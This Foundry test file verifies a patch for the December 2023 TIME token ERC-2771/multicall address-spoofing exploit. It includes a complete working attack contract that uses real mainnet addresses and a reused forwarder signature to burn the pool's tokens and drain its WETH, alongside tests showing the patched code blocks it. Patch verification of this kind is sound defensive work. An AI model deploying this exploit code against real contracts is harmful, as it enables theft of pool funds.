// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the TIME (ChronoTech, Dec 2023) ERC-2771 + Multicall address spoofing.
//
// The fix (patch/fix.diff) is thirdweb's "Patch extension/Multicall" change (#588):
// when multicall() is reached through a trusted forwarder (msg.sender != _msgSender()),
// every sub-call is delegatecalled with the verified _msgSender() appended, so the
// sub-call's trailing 20 bytes are the signer again instead of caller-chosen bytes.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain TokenERC20 implementation's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode. TIME (0x4b0E…0a29) delegatecalls the TokenERC20
// implementation 0x303a…066a, so the implementation is etched.
//
// Run: _shared/run_poc.sh 2023-12-TIME_exp -vv

interface IForwarderP {
    struct ForwardRequest {
        address from;
        address to;
        uint256 value;
        uint256 gas;
        uint256 nonce;
        bytes data;
    }

    function getNonce(address from) external view returns (uint256);
    function execute(ForwardRequest memory req, bytes memory signature) external payable returns (bool, bytes memory);
}

interface ITIMEP is IERC20 {
    function burn(uint256 amount) external;
    function multicall(bytes[] memory data) external returns (bytes[] memory results);
}

ITIMEP constant TIME_P = ITIMEP(0x4b0E9a7dA8bAb813EfAE92A6651019B8bd6c0a29);
IWETH constant WETH_P = IWETH(payable(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2));
Uni_Pair_V2 constant PAIR_P = Uni_Pair_V2(0x760dc1E043D99394A10605B2FA08F123D60faF84);
Uni_Router_V2 constant ROUTER_P = Uni_Router_V2(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
IForwarderP constant FORWARDER_P = IForwarderP(0xc82BbE41f2cF04e3a8efA18F7032BDD7f6d98a81);
address constant RECOVER_ADDR = 0xa16A5F37774309710711a8B4E83b068306b21724;

/// The DeFiHackLabs attack from test/TIME_exp.sol, moved into its own contract so it can
/// run against both versions (same request, same reused signature). It sends whatever ETH
/// it ends with back to the caller.
contract TimeAttacker {
    function run() external payable {
        TIME_P.approve(address(ROUTER_P), type(uint256).max);
        WETH_P.approve(address(ROUTER_P), type(uint256).max);
        WETH_P.deposit{value: msg.value}();
        _swap(address(WETH_P), address(TIME_P), WETH_P.balanceOf(address(this)));

        uint256 amountToBurn = 62_227_259_510 * 1e18;
        bytes[] memory datas = new bytes[](1);
        datas[0] = abi.encodePacked(ITIMEP.burn.selector, amountToBurn, address(PAIR_P));
        bytes memory data = abi.encodeWithSelector(ITIMEP.multicall.selector, datas);

        IForwarderP.ForwardRequest memory request = IForwarderP.ForwardRequest({
            from: RECOVER_ADDR,
            to: address(TIME_P),
            value: 0,
            gas: 5e6,
            nonce: 0,
            data: data
        });
        bytes32 r = 0x9194983a3dbfb5779c09c95f5d830d8435d9ce88b383752c3dfb8a1b84b8c9f5;
        bytes32 s = 0x11b7c750f1334e2f26ca9be32c2d070a4a023edf745b02468d6cba9a15a494c6;
        uint8 v = 27;
        FORWARDER_P.execute(request, abi.encodePacked(r, s, v));

        PAIR_P.sync();
        _swap(address(TIME_P), address(WETH_P), TIME_P.balanceOf(address(this)));
        WETH_P.withdraw(WETH_P.balanceOf(address(this)));
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "forward failed");
    }

    function _swap(address tokenIn, address tokenOut, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        ROUTER_P.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amount, 0, path, address(this), block.timestamp + 1000
        );
    }

    receive() external payable {}
}

contract TIMEPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x303a41300baeb37a1028af017b17b8a6edc3066a.hex";
    address constant IMPLEMENTATION = 0x303A41300BAEb37A1028Af017B17B8A6edC3066a;
    bytes32 constant TYPEHASH =
        keccak256("ForwardRequest(address from,address to,uint256 value,uint256 gas,uint256 nonce,bytes data)");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_730_462);
        vm.label(address(TIME_P), "TIME");
        vm.label(IMPLEMENTATION, "TokenERC20 implementation");
        vm.label(address(PAIR_P), "TIME/WETH pair");
        vm.label(address(FORWARDER_P), "Forwarder");
        vm.label(RECOVER_ADDR, "recoverAddr");
    }

    function _applyPatch() internal {
        vm.etch(IMPLEMENTATION, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (TimeAttacker) {
        return new TimeAttacker{salt: bytes32(uint256(0x713e))}();
    }

    /// Control: on the original code the forwarded multicall burns the pair's TIME and
    /// the sellback drains its WETH.
    function test_vulnerable_spoofedBurnDrainsPool() public {
        uint256 pairWethBefore = WETH_P.balanceOf(address(PAIR_P));
        uint256 supplyBefore = TIME_P.totalSupply();
        TimeAttacker attacker = _newAttacker();
        uint256 ethBefore = address(this).balance;
        vm.deal(address(this), ethBefore + 5 ether);
        attacker.run{value: 5 ether}();
        uint256 ethOut = address(this).balance - ethBefore;
        emit log_named_decimal_uint("vulnerable: ETH back from 5 ETH in", ethOut, 18);
        emit log_named_decimal_uint(
            "vulnerable: pair WETH lost", pairWethBefore - WETH_P.balanceOf(address(PAIR_P)), 18
        );
        emit log_named_decimal_uint("vulnerable: TIME burned", supplyBefore - TIME_P.totalSupply(), 18);
        assertGt(ethOut, 90 ether, "vulnerable pair should be drained");
        assertEq(supplyBefore - TIME_P.totalSupply(), 62_227_259_510 * 1e18, "pair's TIME burned");
    }

    /// The patched token: the same forwarded burn targets the signer (recoverAddr), who holds
    /// no TIME, so it reverts and the pair keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWethBefore = WETH_P.balanceOf(address(PAIR_P));
        uint256 pairTimeBefore = TIME_P.balanceOf(address(PAIR_P));
        uint256 supplyBefore = TIME_P.totalSupply();
        emit log_named_decimal_uint("recoverAddr TIME balance", TIME_P.balanceOf(RECOVER_ADDR), 18);
        TimeAttacker attacker = _newAttacker();
        uint256 ethBefore = address(this).balance;
        vm.deal(address(this), ethBefore + 5 ether);

        vm.expectRevert(bytes("ERC20: burn amount exceeds balance"));
        attacker.run{value: 5 ether}();

        emit log_named_decimal_uint("patched: pair WETH", WETH_P.balanceOf(address(PAIR_P)), 18);
        emit log_named_decimal_uint("patched: pair TIME", TIME_P.balanceOf(address(PAIR_P)), 18);
        assertEq(WETH_P.balanceOf(address(PAIR_P)), pairWethBefore, "pair WETH unchanged");
        assertEq(TIME_P.balanceOf(address(PAIR_P)), pairTimeBefore, "pair TIME unchanged");
        assertEq(TIME_P.totalSupply(), supplyBefore, "no TIME burned");
        assertEq(address(this).balance, ethBefore + 5 ether, "attacker keeps only its own 5 ETH");
    }

    /// A real meta-transaction still works: a signer's forwarded multicall transfers and
    /// burns the signer's own tokens, even with a spoofed address appended to a sub-call.
    function test_patched_forwardedMulticallActsForSigner() public {
        _applyPatch();
        (address user, uint256 key) = makeAddrAndKey("user");
        address bob = makeAddr("bob");
        _buyTime(user, 0.1 ether);
        uint256 userBal = TIME_P.balanceOf(user);
        uint256 pairTime = TIME_P.balanceOf(address(PAIR_P));
        uint256 supplyBefore = TIME_P.totalSupply();
        assertGt(userBal, 1000e18, "user bought TIME");

        bytes[] memory calls = new bytes[](2);
        calls[0] = abi.encodeWithSelector(IERC20.transfer.selector, bob, 100e18);
        // The attack's trick: a sub-call whose last 20 bytes name the pair.
        calls[1] = abi.encodePacked(ITIMEP.burn.selector, uint256(50e18), address(PAIR_P));
        IForwarderP.ForwardRequest memory req = IForwarderP.ForwardRequest({
            from: user,
            to: address(TIME_P),
            value: 0,
            gas: 1e6,
            nonce: FORWARDER_P.getNonce(user),
            data: abi.encodeWithSelector(ITIMEP.multicall.selector, calls)
        });
        FORWARDER_P.execute(req, _sign(key, req));

        assertEq(TIME_P.balanceOf(bob), 100e18, "bob received the forwarded transfer");
        assertEq(TIME_P.balanceOf(user), userBal - 150e18, "transfer and burn came out of the signer");
        assertEq(TIME_P.balanceOf(address(PAIR_P)), pairTime, "pair untouched");
        assertEq(TIME_P.totalSupply(), supplyBefore - 50e18, "50 TIME burned from the signer");
    }

    /// Direct (non-forwarded) multicall is unchanged.
    function test_patched_directMulticallStillWorks() public {
        _applyPatch();
        address user = makeAddr("user2");
        address bob = makeAddr("bob2");
        _buyTime(user, 0.1 ether);
        uint256 userBal = TIME_P.balanceOf(user);

        bytes[] memory calls = new bytes[](2);
        calls[0] = abi.encodeWithSelector(IERC20.transfer.selector, bob, 10e18);
        calls[1] = abi.encodeWithSelector(IERC20.approve.selector, bob, 7e18);
        vm.prank(user);
        TIME_P.multicall(calls);

        assertEq(TIME_P.balanceOf(bob), 10e18);
        assertEq(TIME_P.balanceOf(user), userBal - 10e18);
        assertEq(TIME_P.allowance(user, bob), 7e18);
    }

    function _buyTime(address who, uint256 wethIn) internal {
        vm.deal(who, wethIn);
        vm.startPrank(who);
        WETH_P.deposit{value: wethIn}();
        WETH_P.approve(address(ROUTER_P), wethIn);
        address[] memory path = new address[](2);
        path[0] = address(WETH_P);
        path[1] = address(TIME_P);
        ROUTER_P.swapExactTokensForTokensSupportingFeeOnTransferTokens(wethIn, 0, path, who, block.timestamp);
        vm.stopPrank();
    }

    function _sign(uint256 key, IForwarderP.ForwardRequest memory req) internal view returns (bytes memory) {
        bytes32 domain = keccak256(
            abi.encode(
                keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),
                keccak256("GSNv2 Forwarder"),
                keccak256("0.0.1"),
                block.chainid,
                address(FORWARDER_P)
            )
        );
        bytes32 structHash =
            keccak256(abi.encode(TYPEHASH, req.from, req.to, req.value, req.gas, req.nonce, keccak256(req.data)));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(key, keccak256(abi.encodePacked("\x19\x01", domain, structHash)));
        return abi.encodePacked(r, s, v);
    }

    receive() external payable {}
}
